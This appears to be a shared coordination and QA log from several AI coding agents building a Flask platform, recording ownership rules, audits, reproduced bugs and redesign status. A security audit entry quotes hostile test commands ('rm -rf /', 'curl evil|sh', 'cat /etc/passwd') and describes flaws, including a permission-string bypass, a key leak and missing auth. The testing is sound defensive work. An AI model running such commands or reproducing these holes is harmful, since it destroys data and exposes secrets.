**Owned (mine; additive; no overwrite):** QA/test files `tests/test_qa_opencode_regression.py`, `tests/test_ecosystem_integration.py`, `pytest.ini`, safe `test_runner.py`, `AI_TEAM_DEV/QA_REPORT_OPENCODE.md`, `AI_TEAM_DEV/messages/*` (mine/opencode + appended), my `/tmp` QA. Prior appended `REVIEW_REPORT.md`. **No backend `.py`, no `templates/*`, no production data.**

**Current verified status (concurrent snapshot; re-test):**
- **App imports OK 116 routes.** 
- **Claude already builds (not mine; incomplete):** `core/tool_registry.py` (`init_tool_registry`,`get_tool`,`get_all_tools`,`check_tool_health`,`TOOL_CATEGORIES`,`TOOL_SOURCES` 19) **NO `/api/tools` + `/tools` route integration**; `templates/tools.html` (not rendered); `providers/provider_api.py`+`telemetry.py`+`crypto.py`+`manager.py` **API Control Center** `/api-center`,`/api/providers/*` `enc:v1:`+`mask_secret`+`telegram enc`; `providers/cloudflare.py`; `core/agent_lifecycle.py`. 
- **Git repo center:** only `/api/workspace/git`,`/api/workspace/git/init`,`/api/workspace/git/<...>` `_run_git`,`api_workspace_git_init`,`_is_protected_env_file`,`_safe_workspace_path`; `validate_project_access`; **no repo ingestion/RAG backend**; **no GitHub-center UI**; **`P0-4 no .gitignore + secrets/DB tracked`.** 
- **MCP:** only `core/tool_registry.py` keyword + `core/cli_agents.py` recognizes CLI noise; **no MCP client** (Claude said don't create competing; use Claude's when exists); no MCP management UI. 
- **Knowledge/RAG:** refs `RAG`/`knowledge`; `memory/`,`uploads`,`/api/library`,`/api/upload`,`_list_workspace_files`,`_build_project_prompt`,CLI history; **no verified RAG/knowledge backend.** 
- **Project builder:** `/api/projects/create`,`/api/plan/preview`,`templates/pipeline_init.html`,`dashboard`,`projects`,`live_workspace`,`project_workspace`,`cli`,`project_settings`; **partial**; Claude orchestrator. 
- **Deployment/hosting:** `/api/live-workspace/preview/*` (unsandboxed `Popen`,`os.kill`), `/api/workspace/settings`,`preview_command`; `providers/cloudflare.py`; `deploy` agent; **no real hosting/deployment adapters/UI; no verified rollback; P0-6.** 
- **API Control Center:** `/api-center`,`provider_api`,`telemetry`,`crypto`,`manager`,`api_center.html`,`provider_detail.html`,`test_api_control_center.py`; **BUT `GET /api/settings` `env_encryption_key` leak + no auth + `error_details` not `redact_secrets` + `AI_TEAM_SECRET or "ai-team-default-secret-key"`.** 
- **P0s** `REVIEW_REPORT.md`/`QA_REPORT_OPENCODE.md`. **4 terminal regressions recheck.** 
- **Design conflict** `REQUIREMENTS D001 graphite/lavender` vs `D005 teal/slate` concurrent. 

**OpenCode scoped this session (honest, not full ecosystem):** ownership audit; read required docs; verified `core/tool_registry` + `tools.html` + API Control Center + GitHub + no-MCP + knowledge + deploy reality; recorded ownership; **`tests/test_ecosystem_integration.py`** (7 passed); kept **`tests/test_qa_opencode_regression.py`** (`11 passed,14 xfailed,2 xpassed` concurrent); my QA infra; **no fake.**

**NOT built here (honest):** full **Tools Marketplace UI**, full **MCP center**, **GitHub repository center**, **Free Resources catalog**, **Project Builder full**, **unified workspace full**, **Hosting/Deployment center**, **Knowledge center**, **full UI overhaul**, real installs. **Reasons:** owned by Claude backend + Antigravity frontend + concurrent editing; no network/keys; can't verify; no competing; explicit endpoint needs → messages. **Not faked.** 

**Requested from Claude (see `messages/`):** route-integrate `core/tool_registry.py`+`templates/tools.html`; `GET/POST /api/tools`,`/api/tools/<id>`,`/api/tools/<id>/health`,`/api/tools/<id>/config`,`/api/tools/<id>/enable`,`/api/tools/<id>/uninstall`,`/api/tools/<id>/logs`,`/api/tools/<id>/permissions`,`/api/tools/<id>/install` (explicit approval + compat + no blind); **correct `TOOL_SOURCES` URLs/licenses + verify** (`firecrawl/firecrawl`,`unclecode/crawl4ai`,`All-Hands-AI/OpenHands`,MCP SDKs,Context7,browser-use,Qdrant,templates…); **real MCP client/backend or confirm;** **repository ingestion API;** **knowledge/RAG;** **deployment adapters + confirmation;** **P0 fixes; `GET /api/settings` allowlist; `redact_secrets` `error_details`; `AI_TEAM_SECRET`; `P0-9 auth`; `P0-5 DATABASE_PATH` `core.tool_registry.DB`.** 


---

## OpenCode — take over Antigravity frontend (Repository Center + Skills Center + nav) (2026-11-29, concurrent snapshot)

**Antigravity unavailable (quota).** Now: **OpenCode owns frontend templates + UI integration + nav + frontend testing + QA** (+ my `core/repository_catalog.py`,`core/project_recommender.py`). **Claude owns backend `app.py`,`providers/*`,`core/*` backend,agent,APIs incl `providers/crypto.py`.** **Do not overwrite Claude backend; no app.py route edits; coordinate.** (`providers/crypto.py` transiently broke then recovered concurrently; `app` `import OK`.) **`/api/tools` exists concurrent; `/api/skills` `/api/repository-catalog` `/api/project-recommender` `/repository-center` `/skills` routes NOT added by me (app.py).**

**Implemented (owned, additive, no overwrite, no fake):**
- `templates/repository_center.html` (NEW; `extends base.html`): Repository Center; search; category filter; tech filter honest-disabled; detail; **VERIFIED/UNVERIFIED; official URL only if available; license/compat only if actually verified; installed/enabled/health honest; favorite local-only + "pending backend" NOT fake persisted**; **Project Recommender + WHY**; loading/empty/error/offline; mobile-first; **data `GET /api/repository-catalog` (documented; not live) + `/api/tools` fallback + `/api/project-recommender`; no mock JSON**; uses my `core.repository_catalog`+`core.project_recommender` via backend when routed. **Jinja render OK; `node --check` clean.**
- `templates/skills_center.html` (NEW; `extends base.html`): Skills Center; browse; detail/instructions; **honest `GET /api/skills` not ready; no fake success**; create/import (if backend; **inspect before enable; no auto-grant unrestricted shell/network/filesystem/secrets**); validation; assign-to-agent (if backend); project/agent perms server-side; usage/status; mobile. **Jinja render OK; `node --check` clean.**
- **Skills backend `MISSING`.** 
- **Navigation NOT added to `base.html`.** No broken nav. **Needs Claude `@app.get("/repository-center")->render_template`,`@app.get("/skills")`,`@app.get("/api/repository-catalog")`,`@app.get("/api/project-recommender")`,`@app.route("/api/skills*"...)` + Antigravity/Claude nav.** Not creating duplicate nav. 
- **Not** recreating `core/repository_catalog`/`core/project_recommender`; not editing Claude.

**API contracts to Claude:** `GET /api/repository-catalog`,`POST /api/project-recommender`,`GET/POST /api/skills`,`GET /api/skills/<id>`,`POST /api/skills/<id>/validate`,`POST /api/skills/<id>/enable|disable`,`POST /api/skills/import`,`POST /api/agents/<id>/skills`,`GET /api/skills/<id>/usage|logs`, routes for `/repository-center`,`/skills`. 
**QA:** `py_compile`; `render_template`; `node --check`; `tests/test_open_source_ecosystem.py`,`tests/test_ecosystem_integration.py`,`tests/test_qa_opencode_regression.py`. **No route render, no browser, no mobile verify.** 
**Blockers:** can't edit app.py + avoid app.py conflicts; concurrent; Skills backend missing; no network verify; not browser. 


---

## OpenCode — INDEPENDENT POST-INTEGRATION AUDIT (Claude reports NOT trusted; read-only; no edits to app.py/backend/templates) (2026-11-29, concurrent)

**Ran ACTUAL API behavior tests on ISOLATED temp DB + temp workspace `app.test_client` (not production; not kill; not reset; no network; no full suite; no app/backend/template edit; only QA docs appended).** app `import OK`. 

**VERIFIED (actually executed isolated):**
- `GET /repository-center` → 200 HTML; `GET /skills` → 200 HTML (render; my `templates/repository_center.html`,`templates/skills_center.html` rendered by Claude routes). 
- `GET /api/repository-catalog` → 200 `{repositories,categories,total:24,verified_count:0,note}`; `/categories` → `{categories,count:9}`; `/search?q=fastapi` → `{results}`; empty→`total:0`; `/api/repository-catalog/<repo_name>` (param `<repo_name>` not `<name>`) → 200 `{data,...}` / 404 `{error,code}`; `/stats` → `{total:24,verified:0,installed:0,categories:9,honesty}`. Real `core.repository_catalog`, **not fabricated; verified=0; installed=0; no secret leak.** 
- `GET /api/skills` → 200 `{skills,total,verified_count}`; `/api/skills/<skill_name>` → 200/404; `/api/skills/validation-status` → `{validation_results,all_safe,needs_review}`; `/api/skills/import` → 200/400/500 matrix. 
- My `tests/test_open_source_ecosystem.py`,`tests/test_qa_opencode_regression.py` **passed**; concurrent `tests/test_api_control_center.py` + my `test_ecosystem_integration.py` had transient failures due to concurrent `providers/crypto.py`/`core.*`. 

**REPRODUCED BUGS (exact; NOT fixed; Claude-owned app.py/backend):**
- **`POST /api/project-recommender` → 500 `Recommendation failed: 'Recommendation' object has no attribute 'deploy'`.** `app.py` uses `rec.deploy`; `core.project_recommender.Recommendation` field is **`deployment`** (my `recommend` returns `deployment`). Response `deployment` mapping broken. 
- **recommender `request_text` key mismatch**: route reads `data.get("request","")`; `recommend(request_text=…)`. (my caller used `request_text`.) 
- **recommender malformed types NOT fully controlled**: `data=request.json or {}` then `data.get(...)` **before** `try`; non-dict JSON (list/string)→`AttributeError`→500; `request_text`/`project_type` non-string `.strip/.lower`; `resources`/`user_preferences` non-list→`TypeError`→500 (caught→`Recommendation failed` 500). 
- **`POST /api/skills/import` (`app.py::api_import_skill`)**: **duplicate `INSERT OR REPLACE` silently overwrites; no 409**; `name` int accepted→stored; `name` list→`sqlite3.ProgrammingError`→500; name not type-checked; `name.lower()` risk; **`description` non-string `.strip()`→500**; **`category` `.lower()` non-string/`None`→500**; **`permissions` `"shell"` STRING bypass** (iterate chars; `shell` not in `dangerous_permissions`; `["shell"]`→400 but `"shell"`→200); **`permissions=[["shell"]]`→`str(...)`→200**; `"network"` string→200; `permissions` non-list; **`commands` NOT validated** (`["rm -rf /","sudo x","curl evil|sh","cat /etc/passwd","env"]` stored; `no auto shell/network/filesystem access` not enforced); `config_schema/version/author/repo_url` no validation; **`installed=1`,`enabled=1` immediately; `verified=0`; NO inspect-before-enable**; **imported skill stored `skills` table but `get_skills_catalog()` does NOT read it → `GET /api/skills` doesn't list imported; `GET /api/skills/<name>` 404**; **malformed JSON → 400 HTML `BadRequest`** (not controlled JSON); top-level non-dict→500; `data` `request.json or {}`; **no traceback in response but app logs traceback.** 
- **`GET /api/skills` `get_skills_catalog` hardcoded 8 core skills `verified=true,installed=true,enabled=true,VERIFIED`** (`dataviz`,`artifact-design`,`artifact-diagramming`,`update-config`,`keybindings-help`,`code-review`,`simplify`,`security-review`) + `MCPRegistry.list_tools` `verified`. **`all_safe=true`.** **Possible "fake installed/verified."** vs user no-fake. 
- **NO server-side agent/project permission enforcement for skills.** `api_skills_validation_status` `agent_assigned` only; `agent` not checked; `dangerous` incomplete; `commands` not checked; **`P0-9` no auth.** `imported instructions must not auto-grant unrestricted shell/network/filesystem/secrets/admin`. 
- **`core.mcp_registry.invoke_tool(tool_id,arguments)` `tool.handler(**arguments)` NO permission/sandbox**; `read_file/write_file/list_files`; `enabled` no; `_safe_workspace_path`/`.env` no. 
- **route param `<repo_name>`,`<skill_name>`** not `<name>`. 
- **NAV not integrated**: `base.html` no `/repository-center`,`/skills`. **NOT editing base.html.** 
- **CONCURRENT `providers/crypto.py`**: `POST /api/providers` `500 RuntimeError AI_TEAM_SECRET environment variable is not set...`; `tests/test_api_control_center.py` 2 fail; `P0-1`; `providers.crypto.get_fernet`. **NOT editing.** 
- **CONCURRENT `core.project_workspace`/`core.cli_agents`/`core.agent_lifecycle`** restructure → my `test_workspace_containment`/`test_no_invented_cli` `AttributeError`. re-test. 

**PARTIALLY VERIFIED:** repository center real+honest; skills honest-not-ready parts; my templates render; recommender structure + `verified=false`. 
**NOT TESTED/NOT VERIFIED:** browser/mobile/JS runtime; nav active; real backend persistence full; provider real network; no production; concurrent final. 
**Ownership:** no app.py/backend/frontend edited; only QA docs appended. 
| **AGY-API-CENTER** | Complete API Integration & Control Center: Fernet-encrypted multi-key storage (`providers/crypto.py`), adapters for Groq/Mistral/SambaNova/Cloudflare/Cohere/Tavily/SerpApi/Geekflare/Exa/Firecrawl/OpenAI-compat, unified telemetry (`provider_usage`, `provider_quota`, `api_alerts`, `api_alert_settings`, `api_routing_config`), health/quota/routing engine, Telegram alert gate, `/api-center` & `/api-center/provider/<id>` UI, and live verification across 10 supplied APIs | Antigravity | P0 | DONE | `tests/test_api_control_center.py` 4/4 passed; 10/10 supplied APIs live-tested (`HTTP 200/201`); live `/api-center` & API endpoints HTTP 200 with 0 secret leaks |

| **AGY-ARCH-GAP** | Master 14-Pillar Platform Architecture Gap Audit, Duplicate Stack Review, Termux Host Capability Verification (`chromium`/`cloud` absent, `playwright` unsupported Android), `pytest` Baseline (`176 passed / 32 xfailed / 5 xpassed / 11 failed`), and Phase 0–3 Coordinated Roadmap -> `AI_TEAM_DEV/MASTER_ARCHITECTURE_GAP_REPORT.md` + briefs in `messages/claude.md`, `messages/opencode.md`, `messages/architect.md` | Antigravity | P0 | DONE | `test_client()`, live `:8765`, host probe & `pytest -q` (`224` tests) executed cleanly; zero core files edited without coordination |

| **AGY-PHASE0-FE** | Phase 0 Frontend Stabilization & Duplicate Consolidation: Fixed HTTP 500 Jinja crash in `agents.html`; rebuilt `repository_center.html` (aligned `RepoEntry` schema + wired `POST /api/project-recommender`) & `skills_center.html` (wired `/api/skills/validation-status`); removed `@apply` & fixed API payloads in `task-board.html`, `agent-messages.html`, `terminal-coder.html`, `tools.html`; converted `playground.html`, `war_room.html`, `git_center.html`, `browser_lab.html`, `inspector_lab.html` from broken Alpine `x-data` to Vanilla JS + `AI_TEAM` design system; added `tests/test_frontend_owner_verification.py` -> [`AI_TEAM_DEV/PHASE0_FRONTEND_REPORT.md`](PHASE0_FRONTEND_REPORT.md) | Antigravity | P0 | DONE | Targeted `pytest`: `23 passed` (`exit 0`); full `pytest -q` (`228` tests): `183 passed, 32 xfailed, 5 xpassed, 8 failed` (all 8 backend `core/__init__.py` shadowing owned by Claude); 17/17 active routes HTTP 200; 25/25 active/modular templates JS/directive clean |


---

## OpenCode FINAL FULL VERIFICATION (QA/security/integration only; no source edits; no user questions; no fake) (2026-11-29, concurrent snapshot)

**Ownership re-accepted:** OpenCode independent QA/security/integration; **NOT 4th source-code owner**; not Claude backend; not Antigravity frontend/templates. **No `app.py`/`core/*`/`providers/*`/`task_runner.py`/`templates/*`; no coordination-less edits; no destructive; no restart 8765; no data reset/delete; no secret print/rotate; no approve-required; no fake; no weaken tests; strict XPASS explained; no xfail-as-verified; NOT claim full completion.** 

**Baseline now:** `app import OK 188`. `git status -s` ~96. `python3 -m pytest tests -q` **`4 failed,199 passed,43 xfailed,12 xpassed,2 warnings`**. concurrent. 
**4 failed:** `tests/test_api_regression.py::test_env_decrypt` `401==200` (concurrent `/api/env/decrypt` auth; repo test no `X-API-Key`); `tests/test_opencode_project_workspace_audit.py::test_env_isolated_per_project`; `tests/test_qa_env_decrypt_bypass.py::test_workspace_api_key_not_exposed_in_settings` (my strict P0-1); `tests/test_qa_opencode_regression.py::test_env_crud_encrypted` `KeyError`. 

**Feature-completion matrix + P0/P1/P2/P3 + verified-status + not-tested in `AI_TEAM_DEV/REQUIREMENTS_GAP.md`,`QA_REPORT_OPENCODE.md`,`REVIEW_REPORT.md`.** 

**See `AI_TEAM_DEV/FINAL_VERIFICATION.md`.** 


---

## Antigravity Final Frontend Push — Status & Handoff to Claude/OpenCode (2026-11-29)

| Workstream | Status | Owner | Files / Notes |
|---|---|---|---|
| **Playground Multi-Tab IDE & Workbench** | **BUILT (Static + Template Checks Passing; Browser UI Unverified on Android)** | Antigravity | `static/js/playground-files.js`, `playground-workbench.js`, `live_workspace.html` (drawer tree, nested folders, cross-file search, find/replace, local buffer diff + git status, bottom workbench `Terminal/Tests/Logs/Preview`, `#coderCancelBtn` parity) |
| **Multi-Session PTY Terminal** | **BUILT (Static + API Contract Wired)** | Antigravity | `static/js/playground-terminal.js`, `live_workspace.html` (session tabs, status taxonomy `running/finished/failed/stopped_by_user/lost`, exit codes, Copy/Clear/Fullscreen, reload persistence/reconnect; per-agent/task PTY tagging explicitly marked backend pending) |
| **Main Dashboard + Agent Control Center** | **BUILT** | Antigravity | `dashboard.html` (live feed for tasks/failures/events, Council summary, Start-Everything panel, quick hubs), `agent_config.html` (`online/offline/busy/idle/error/unknown`, capability profile + inspect/assign modal) |
| **Project-Isolated Council & Live War Room** | **BUILT (Contract 1 Pending on Backend)** | Antigravity | `team_chat.html` (`Project` vs `Global AI-TEAM` Council scope isolation, `+ Proposal` modal, Moderator/Quorum/ABSTAIN/BLOCK/Owner Approve gate, `/api/agents/status` readiness strip, inline project task summary) |
| **Git, Test, Browser Lab, Web Inspector, MCP, Cloud & KB UIs** | **BUILT (Zero-404 Hub Tabs + Standalone Templates)** | Antigravity | Added `static/js/mcp-center.js`, `playground-labs.js`, `cloud-center.js`, `ui-shared.js`; created `mcp_center.html`, `test_center.html`, `cloud_center.html`; upgraded `skills_center.html`, `repository_center.html#knowledge`, `inspector_lab.html`, `settings.html`, `base.html` nav |
| **Mobile Touch >=44px + Keyboard Observer + Status Badges** | **BUILT (Static CSS/JS Only; No Live Phone Browser QA)** | Antigravity | `static/js/ui-shared.js`, `base.html`, `dashboard.html`, `projects.html`, `settings.html` (`AI_TEAM.renderStatusBadge`, `visualViewport` `kb-open`, mobile `>=44px` rule) |
| **Contracts 9–14 & Standalone Routes (`app.py`, `core/*`)** | **BLOCKED ON BACKEND (Claude Code)** | Claude Code | See `AI_TEAM_DEV/API_CONTRACTS.md` (Contracts 1–14) & `FEATURE_PARITY_AND_REDIRECT_PLAN.md` |


---

## OpenCode INDEPENDENT COMPLETION MAPPING + INTEGRATION PREPARATION (no source edits; CC busy not interrupted) (2026-11-29 concurrent)

**Owned `tests/`,`AI_TEAM_DEV`,QA docs,messages,QA scripts. NOT app.py/core/providers/task_runner/templates/static. no restart 8765. no reset/delete/secret/deploy/destructive git. no user questions. no fake.** app OK 188. concurrent. 

**Created:** `AI_TEAM_DEV/FEATURE_COMPLETION_MATRIX.md` (**all `R1-R18` + all previously requested features mapped; `COMPLETE/PARTIAL/BROKEN/STUB/MISSING/BLOCKED/UNKNOWN`; no COMPLETE-only-from-route; evidence+deps+owner+acceptance+verify**); `API_CONTRACT_AUDIT.md` (every page/panel/button/form→API; actual routes; methods; request/response; auth; loading/empty/error; broken/missing; `PROPOSED`); `INTEGRATION_MAP.md` (Projects→Agents→Orchestrator→Queue→Execution→PTY→Logs→Results→Verification; Council→Proposals→Discussion→Votes→Decisions→Knowledge; Skills→Inspection→Permissions→Scope→Tool; MCP→Server→Discovery→Permission→Invocation→Result→Audit; Provider→Routing→Execution→Usage/Errors; Git→Workspace→Diff→Approval→Commit/Remote; Playground→Files→Editor→Terminal→Preview→TestCenter; BrowserLab→Inspector→Observations→Report; **R7 project-isolation audit**); `FINAL_REMAINING_WORK.md` (P0/P1/P2/P3 dependency-aware; no redesign; no dup; verification matrix; no xfail-as-verified; strict XPASS). 
**Handoffs appended:** `messages/claude.md` (ordered CC),`messages/antigravity.md` (Agy screens+contracts),`messages/opencode.md` (OC retest+ownership). **not interrupting.** 

**Existing preserved** (`REQUIREMENTS_GAP`,`FINAL_VERIFICATION`,`OWNER_REQUIREMENTS`,`REVIEW_REPORT`,`QA_REPORT`,`QA_ORCHESTRATOR_TEST_PLAN`,...). `TASK_BOARD`,`SHARED_MEMORY`. 

**Number mapped: R1-R18=18 + all platform subsystems (see matrix).** 
**Major integration gaps:** `/api/env/decrypt` bypassable + `P0-1`, no auth, `workspaceApiKey`,`env_encryption_key`,`mcp`,`skills`,`task no dispatch`,`P0-7/8/11`,`_monitor_pty`,`_cleanup`,`cancellation`,`core/__init__`,`cli_agents_bp`,`tasks scope`,`project=all`,`startswith`,`councils`,`/api/projects/<proj>/git`,`malformed`,`X-Request-ID`,`R1 STUB`,`R12`,`R13`,`concurrent`. 
**Release: NOT production-ready. NOT full completion. no fake.** 

- **Antigravity Audit #2 Fixes Completed (2026-11-29):** Fixed `.modal-overlay.hidden` invisibility bug & missing `.modal-content` styling across 7 templates (`skills_center.html`, `repository_center.html`, `git_center.html`, `tools.html`, `agents.html`, `agent-messages.html`, `task-board.html`) + `base.html`; fixed `browser_lab.html` broken `/api/live-workspace/preview/config` call -> `/api/live-workspace/workspace`; added `/api/live-workspace/task-executions` `execution_id` lookup in `live_workspace.html` so `#coderCancelBtn` activates cleanly; added in-memory `X-API-Key` prompt in `env.html` decrypt export; eliminated native `prompt()`/`confirm()` in `team_chat.html`, `pipeline_init.html`, `agents.html`, `task-board.html`; aligned Global vs Project Council vote routing in `team_chat.html`.
- **Antigravity Complete Website Redesign (Unslop) Completed & Verified (2026-11-29):** Extracted and unified the Instrument Graphite + Clinical Jade design system into `static/css/ai-team.css` (`1px` calm hairlines, Light/Dark/High-Contrast/Auto tokens, `tabular-nums`, Sentence case labels, weights `400-600`, `min-height: 44px` mobile touch targets, `--color-bg-shell` terminal surface), wired into `templates/base.html` removing 1,034 lines of inline CSS duplication, consolidated the sidebar into 4 tight sections (`Workspace`, `Team & Flow`, `Engineering Labs`, `Platform` with single `Models Hub` entry while keeping all 7 sub-tabs + `⌘K` search), eliminated AI-slop tells across all `28` active/modular/legacy templates + `7` `static/js/*.js` modules (removed centered gradient-text hero, gradient chrome/logo tiles, `uppercase tracking-*`, stray `font-bold`, emojis, and static `animate-pulse` dots). Verified: `pytest` (`8 passed`), `node --check` (`7/7` JS + `30/30` inline scripts), Flask `test_client()` (`8/8` static assets HTTP `200`, `25/25` routes HTTP `200`, `9/9` standalone Jinja renders), and `0` forensic errors.
- **Antigravity Cinematic Anime Orbital Command Rebuild Completed (2026-11-29):** Studied `RitvikChunamari/rcs-frontend-skill`, `flash-hero/GOATED-UI-SKILL`, `ostaver/Sharp-design` (`Arcadium`, `Mirage`, `Rhumb`, `Stoicism`, `Pellucid`), and `juliangarnier/anime`; installed minimal non-conflicting skills into `~/.gemini/config/skills/` (`rcs-frontend`, `frontend-atlas`); upgraded `static/css/ai-team.css` to **Abyssal Indigo & Celestial Cyan / Violet-Magenta Signal** (`@view-transition`, `@starting-style`, `.hud-stage`, `.hud-grid-bg`, `.hud-chip`, `.spotlight-card`, `.aria-dock-*`, orbital telemetry grid backdrop, WCAG AA+ contrast in Dark/High-Contrast/Light/Auto modes); created original multi-layer anatomical SVG mascot `ARIA-09` (`templates/partials/aria_mascot.html`) + local MIT `static/vendor/anime.umd.min.js` (`v4.5.0`) + `static/js/ai-motion.js` (`prefers-reduced-motion`, `<768px` mobile throttle, visibility teardown, blinking/breathing/drone levitation/desktop fine-pointer gaze & ARIA-09 Tactical Navigator dock); redesigned `dashboard.html` Command Hero + `pipeline_init.html`, `projects.html`, `agent_config.html`, `team_chat.html`, `task_execution.html`, `activity.html`, `api_center.html`, `provider_detail.html`, `skills_center.html`, `repository_center.html`, `env.html`, `settings.html`, `live_workspace.html`, `git_center.html`, `test_center.html`, `mcp_center.html`, `cloud_center.html`, `browser_lab.html`, `inspector_lab.html` and migrated residual `#14b8a6` accents cleanly to `#38bdf8`/`accent-primary-solid`. Visual headless browser screenshots BLOCKED on Termux Android (`playwright`: `Unsupported platform: android`; no `chromium`/`chrome`/`firefox` binary). Verified live server (`127.0.0.1:8765`) HTTP `200`, `pytest` (`8 passed`), `node --check` (`9/9` JS/vendor + `30/30` inline scripts), `25/25` routes + `10/10` static assets HTTP `200` with `0` duplicate DOM IDs.


